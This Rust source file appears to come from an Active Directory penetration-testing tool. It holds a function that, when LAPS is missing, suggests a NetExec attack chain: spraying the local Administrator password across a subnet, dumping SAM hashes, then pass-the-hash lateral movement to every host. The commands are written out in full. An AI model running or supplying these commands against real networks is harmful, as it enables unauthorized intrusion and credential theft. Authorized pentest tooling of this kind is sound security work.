use super::*;

pub(super) fn append(result: &ScanResult, dc: &str, suggestions: &mut Vec<AttackSuggestion>) {
    // No LAPS -> local admin password reuse attack chain (documented in multiple real pentests)
    // This is the #5 gap from real pentest analysis - appear at L3 when computers are enumerated
    if !result.laps_deployed && result.computers.len() > 1 {
        let computers_count = result.computers.iter().filter(|c| c.enabled).count();
        if computers_count > 0 {
            suggestions.push(AttackSuggestion {
                id:       "no-laps-pth-chain",
                title:    "No LAPS: local admin password likely reused - spray then PTH across domain",
                severity: "HIGH",
                tool:     "nxc (NetExec) / CrackMapExec",
                command:  format!(
                    "# Step 1: Spray common local admin passwords across all hosts:\nnxc smb {dc}/24 -u Administrator -p 'Admin@123' --local-auth\n\
                    # Step 2: Dump SAM on first hit to get NT hash:\nnxc smb <target> -u Administrator -p '<pass>' --local-auth --sam\n\
                    # Step 3: PTH across all {count} hosts:\nnxc smb {dc}/24 -u Administrator -H '<NT_HASH>' --local-auth --shares",
                    dc = dc, count = computers_count
                ),
                why: format!(
                    "LAPS not deployed on {count} computer(s) - local admin 'Administrator' likely shares the same password across all machines (observed in 70%+ of real pentests without LAPS)",
                    count = computers_count
                ),
            });
        }
    }
}
